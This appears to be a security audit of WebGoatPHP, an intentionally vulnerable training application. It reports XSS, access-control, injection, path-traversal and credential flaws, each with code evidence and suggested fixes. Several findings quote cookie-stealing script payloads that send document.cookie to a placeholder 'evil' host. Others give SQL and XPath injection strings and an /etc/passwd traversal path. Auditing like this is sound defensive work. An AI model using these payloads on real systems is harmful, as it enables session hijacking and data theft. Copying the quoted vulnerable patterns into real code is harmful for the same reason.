
## challenges/single/AccessControlMatrix/index.php

### [MEDIUM] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
...
$this->htmlContent .= $string;
```
- **Explanation**: `$_POST['user']` and `$_POST['resource']` are interpolated directly into HTML that is appended to the page content without `htmlspecialchars()` or any output encoding. An attacker who can submit a crafted POST (e.g., via a forged form or by inducing the request) with `resource` = `<script>document.location='http://evil/?c='+document.cookie</script>` gets script executed in the victim's browser in the context of the application, enabling session hijacking or CSRF against the logged-in user. Note the SQL lookup itself is parameterized (line 152), so injection there is not an issue; only the output encoding flaw is.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing authorization on delete action (broken access control)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-862
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The delete action is performed for any logged-in user who submits a `user` id other than their own. There is no check that the logged-in user has an admin/manager role — the role is fetched but only used to mark the lesson complete, never to authorize the operation. An authenticated employee can tamper with the POST `action`/`user` parameters (the form itself only offers "View"/"Logout") and delete any user record, including admins, causing loss of data and privilege bypass.

### [HIGH] Unauthorized access to sensitive user data via View action (IDOR)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89, 202-243`
- **CWE**: CWE-639
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
...
$userDetails = $this->getUsers($_POST['user']);
...
    <th>Credit Card</th>
    <td>$userDetails[cc_no]</td>
```
- **Explanation**: `showScreen3()` displays the full record (salary, credit card number, card limit, address, phone) of whatever `user` id is posted, without verifying the id belongs to the currently logged-in user or that the user's role permits viewing others' data. An employee, whose UI only shows their own record, can POST `action=View&user=<any id>` to enumerate and read all other employees'/admins' sensitive financial data.

### [MEDIUM] Passwords stored and compared in plaintext
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265, 305-322`
- **CWE**: CWE-256
- **Evidence**:
```
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
...
'(role, first_name, last_name, password, ...) values
('employee', 'Larry', 'Stooge', 'larry', ...
```
- **Explanation**: Passwords are seeded as plaintext strings and authentication compares the raw password. Anyone with database read access (e.g., via another injection or SQL dump) obtains all credentials in cleartext, and passwords are reusable across systems. Passwords should be stored as salted hashes (e.g., `password_hash`).

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication bypass via exception handling
- **File**: `challenges/single/FailOpenAuthentication/index.php:87-91`
- **CWE**: CWE-288
- **Evidence**:
```
                } catch (\Exception $e) {
                    // Because of the exception session
                    // is not deleted and Login in successful
                    $this->setCompleted(true);
                }
```
- **Explanation**: The session data (`self::SESSION_NAME`) is written at line 76 *before* credentials are validated. If credential comparison at line 79 throws an exception (e.g., due to a missing/malformed `password` parameter or unexpected input), the `catch` block swallows the error without deleting the session. Execution then falls through to line 99, where `getSessionData()` returns the attacker-controlled username and `showWelcomeMessage()` treats the user as logged in — authentication is bypassed without any valid credentials. The correct behavior on failure (delete session, line 84) is skipped on the error path, which is the definition of a fail-open check.

### [HIGH] Reflected/stored XSS in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```
        $this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: `$username` comes directly from `$_POST['username']` (line 76, `saveSessionData`) with no HTML encoding, and is echoed into the page. An attacker submits `username=<script>document.location='//evil/?c='+document.cookie</script>` (alone, or combined with the fail-open bypass above to reach the logged-in state); the payload is persisted in session data and executed in the victim's browser on the welcome page, enabling session theft/defacement.

### [LOW] Hardcoded credentials in source
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME = "webgoat";
    const PASSWORD = "webgoat";
```
- **Explanation**: Valid credentials are hardcoded in plaintext in source control; anyone with source access (or the repo) can log in as the legitimate user. Passwords should be stored as salted hashes and loaded from configuration/secrets, not source.

## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Forced browsing – unprotected configuration page
- **File**: `challenges/single/ForcedBrowsing/index.php:64-67`
- **CWE**: CWE-288 (Authentication Bypass by Alternate Path) / CWE-425 (Missing Authorization on Direct Request)
- **Evidence**:
```
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: Access to the sensitive configuration page is gated only by a guessable URL pattern (`.../conf`), with no authentication or authorization check whatsoever. Any unauthenticated user who requests the `/conf` route receives the configuration page ("You can reset the admin password"). This is the intended lesson scenario for the challenge, but in the code as written it constitutes a real broken-access-control issue: an attacker can bypass the UI and reach administrative functionality by simply browsing directly to the hidden URL.

Note: this vulnerability is the deliberate teaching goal of the lesson; there are no additional injection, XSS, path traversal, or other flaws in this file (the regex on `$_REQUEST['__r']` is only matched, never executed or echoed, and `file_get_contents` uses a fixed local path).

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Reflected XSS in password-recovery message
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: `$_POST['username']` is interpolated directly into HTML without escaping. An attacker can submit a crafted POST request with `username=<script>document.location='//evil.com/?c='+document.cookie</script>` (plus `color=green` to pass the check, or even without passing it — the injection only renders on success, so color must be "green"). The attacker can host a page that auto-submits this POST to the victim, and the injected script executes in the victim's session on the WebGoatPHP origin, allowing cookie theft/session hijacking. `htmlspecialchars()` should be applied before output.

## challenges/single/HTTPOnly/index.php

### [LOW] Session cookie set without HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u` (styled as a session token, `SESSION-123456678`) is emitted with the `$httponly` parameter explicitly set to `false`. In the context of this lesson's XSS category, any reflected/stored XSS on the page allows JavaScript to read the cookie via `document.cookie` and exfiltrate it to an attacker. Note: this appears to be intentional for the training lesson (the toggle on line 76 flips the flag), and the token value is a hardcoded dummy, which limits real impact — hence LOW severity rather than a higher rating. In a production application, an authentication/session cookie must never be set with `httponly = false`.

## challenges/single/HiddenFields/index.php

### [MEDIUM] Client-side price tampering (trusting hidden form field)
- **File**: `challenges/single/HiddenFields/index.php:65-70`
- **CWE**: CWE-602 (Client-Side Enforcement of Server-Side Security) / CWE-472
- **Evidence**:
```php
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The unit price is transmitted from the client in a hidden form field and the server trusts it when computing the charged amount. An attacker can intercept the request (e.g., with a proxy) and set `price` to any value (e.g., `0` or `1`), causing the application to charge an arbitrary amount — a classic e-commerce parameter tampering flaw. Prices must be derived from server-side data, never from client input. (Note: this is the intended vulnerability of the training lesson, but the insecure pattern is real and present in the code.)

_No other vulnerabilities found._ — the echoed `$amountCharged` is the numeric result of a multiplication, so no XSS or injection sink exists here.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unsanitized POST input
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```
$userName = urldecode($_POST['username']);
...
$this->htmlContent .= " $userName";
```
- **Explanation**: User-supplied `$_POST['username']` is URL-decoded and echoed directly into the HTML page without any output encoding (`htmlspecialchars`/`htmlentities`). Only `\n` is replaced with `<br>`, and only in the "success" branch — attacker-supplied input such as `<script>document.location='//evil/?c='+document.cookie</script>` is rendered as markup in the victim's browser, allowing arbitrary JavaScript execution (session hijacking, defacement, phishing). Note: in the failure branch the raw value is also emitted unescaped, so the XSS works regardless of whether `\n` is present.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated POST parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `$_POST['station']` (line 106) is passed unvalidated and unparameterized into the query, allowing an attacker to inject arbitrary SQL (e.g., `101 OR 1=1`, or stacked/UNION queries depending on the `\jf::SQL` implementation) to dump or manipulate database data.

### [HIGH] Reflected XSS in echoed query output
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw `$_POST['station']` value is reflected into HTML without `htmlspecialchars()`, so a request like `station=<script>alert(1)</script>` executes attacker-supplied JavaScript in the victim's browser (session theft/defacement via crafted POST form).

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal / Arbitrary File Read via `$_POST['file']`
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    ...
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly with the allowed directory with no validation or canonicalization. By submitting `../index.php` (or `../../..//etc/passwd` depending on deployment), an attacker can read arbitrary files readable by the web server user on the host. This is intentional for the lesson goal, but it remains a genuine arbitrary-file-read vulnerability in the code (e.g. it can be used to read the application's own source, configuration, or system files). Additionally, `$fileName` at line 91 is echoed into HTML unescaped, enabling reflected XSS via a crafted `file` value containing `<script>` tags — fix by validating with `basename()`/realpath containment and encoding output with `htmlspecialchars()`.

## challenges/single/SessionFixation/index.php

### [HIGH] Stored/reflected XSS via unsanitized email content echo
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
...
$this->htmlContent .= $emailContent;
```
- **Explanation**: The raw `$_POST['content']` is stored in the session and later concatenated directly into the HTML response with no escaping. An attacker can submit an email containing `<script>document.location='//evil/?c='+document.cookie</script>` (the `"SID="` check is trivially satisfied by embedding it anywhere, e.g. inside the payload). The payload persists in the session and executes when Stage 2 is rendered, leading to cookie theft / session hijack of the victim's PHP session.

### [HIGH] Reflected XSS via `HTTP_HOST` injection
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-79
- **Evidence**:
```php
$anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";
```
- **Explanation**: `Host` is an attacker-controlled request header. When the link is visited, the host header is interpolated unescaped into an HTML attribute, allowing e.g. `Host: "><script>alert(1)</script>` to inject markup into the page (and additionally enabling host-header poisoning of the generated link for phishing).

### [MEDIUM] Hardcoded credentials
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Plaintext credentials in source code; anyone with source access (or reading the hints displayed to users) obtains valid login credentials, bypassing the authentication step.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Weak authentication cookie using trivially reversible encoding and hardcoded salt
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:35,72,131-138`
- **CWE**: CWE-347 (also CWE-798 hardcoded secret, CWE-327)
- **Evidence**:
```
const SALT = "12345";
...
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
...
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }
    return strrev($string);
}
```
- **Explanation**: The auth cookie value is merely the username concatenated with a hardcoded salt `12345`, then obfuscated with a Caesar shift (+1 per character) and string reversal. This is trivially reversible by any attacker who inspects one cookie, and valid values for all three accounts (`webgoat`, `owasp`, `alice`) can be forged offline (e.g. `alice12345` → shifted/reversed). Forged cookies grant full authentication impersonation of any user (lines 89–99 trust the cookie value alone), with no server-side session, no signature, and no secret.

### [MEDIUM] Hardcoded default credentials and static per-user secrets
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35,71,74`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
...
if ($_POST['username'] == self::USERNAME1 && $_POST['password'] == self::USERNAME1) {
```
- **Explanation**: Passwords equal usernames and are stored in source code; anyone with access to the source (or guessing) obtains valid credentials for `webgoat` and `owasp`. The same static values are reused to construct authentication tokens, so compromise of the source yields both credentials and forged session tokens.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath injection via unsanitized POST input
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied `$_POST['username']` and `$_POST['pass']` are concatenated directly into an XPath 1.0 expression with no escaping or parameterization. An attacker can break out of the string literal, e.g. submitting username `' or 'a'='a` with password `' or 'a'='a`, producing `employee[loginID='' or 'a'='a' and passwd='' or 'a'='a']` which matches every employee. This bypasses authentication logic and, as exploited by this lesson's completion condition (`count($employees) > 1` at line 76), leaks all employee records (loginID, account number, salary) rendered at lines 81–88. Boolean-based XPath injection (e.g. using `substring()` in crafted predicates) also allows full extraction of the XML document contents, including fields not shown in the table.

Note: the reflected employee data at lines 82–87 is interpolated into HTML without `htmlspecialchars()`, but since the data originates from the static `employees.xml` and cannot be attacker-controlled through this injection (XPath 1.0 cannot construct arbitrary strings here), no directly exploitable XSS is present in the shown code.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unvalidated PIN echoed into HTML
- **File**: `challenges/single/XSS1/index.php:71-72`
- **CWE**: CWE-79
- **Evidence**:
```
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `$_POST['pin']` is interpolated directly into the HTML response without any output encoding (`htmlspecialchars`) or validation failure escaping. A request such as `pin=<script>fetch('http://evil/?c='+document.cookie)</script>` passes through the invalid branch and the payload is rendered in the page, allowing an attacker to execute arbitrary JavaScript in a victim's browser (cookie theft, session hijacking). Note: this is intentional for a WebGoat-style training lesson, but as source code it is a real reflected XSS sink.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS)
- **File**: `challenges/single/XSS2/index.php:65,78`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
...
foreach ($allMessages as $message) {
    $this->htmlContent .= "<li>$message[message]</li>";
}
```
- **Explanation**: User-supplied `$_POST['message']` is stored in the database without sanitization and later rendered directly into the HTML page without `htmlspecialchars()`/output encoding. An attacker can submit `<script>document.location='http://evil/?c='+document.cookie</script>` as a message; every user (including victims with higher privileges) who loads the page executes the payload in the application's origin, enabling cookie/session theft, session hijacking, and keylogging. The payload persists in the database and fires on every page load until reset — classic stored XSS.

(Note: this file appears to be an intentionally vulnerable training lesson, but as shipped code it is an exploitable stored XSS.)

## challenges/single/XSS3/index.php

### [HIGH] Cross-Site Scripting via unsanitized user input passed to addMessage
- **File**: `challenges/single/XSS3/index.php:61-63`
- **CWE**: CWE-79
- **Evidence**:
```
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The raw `$_POST['message']` value is passed to `addMessage()` without any sanitization or output encoding. The message is rendered back into the lesson page (`$this->htmlContent` / messages area), so an attacker who submits a payload such as `<script>document.location='http://evil/?c='+document.cookie</script>` achieves JavaScript execution in any user viewing the page (stored XSS). Impact includes session hijacking, credential theft, and defacement of the lesson page for other users. The input should be escaped with `htmlspecialchars(..., ENT_QUOTES, 'UTF-8')` before being rendered.
